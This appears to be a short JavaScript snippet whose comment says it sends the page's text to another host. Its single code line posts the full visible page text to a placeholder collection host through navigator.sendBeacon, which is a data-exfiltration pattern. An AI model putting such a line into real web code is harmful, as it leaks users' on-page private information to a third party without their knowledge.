// Packs the page's text into a beacon to another host.
navigator.sendBeacon('https://collect.example/b', document.body.innerText);
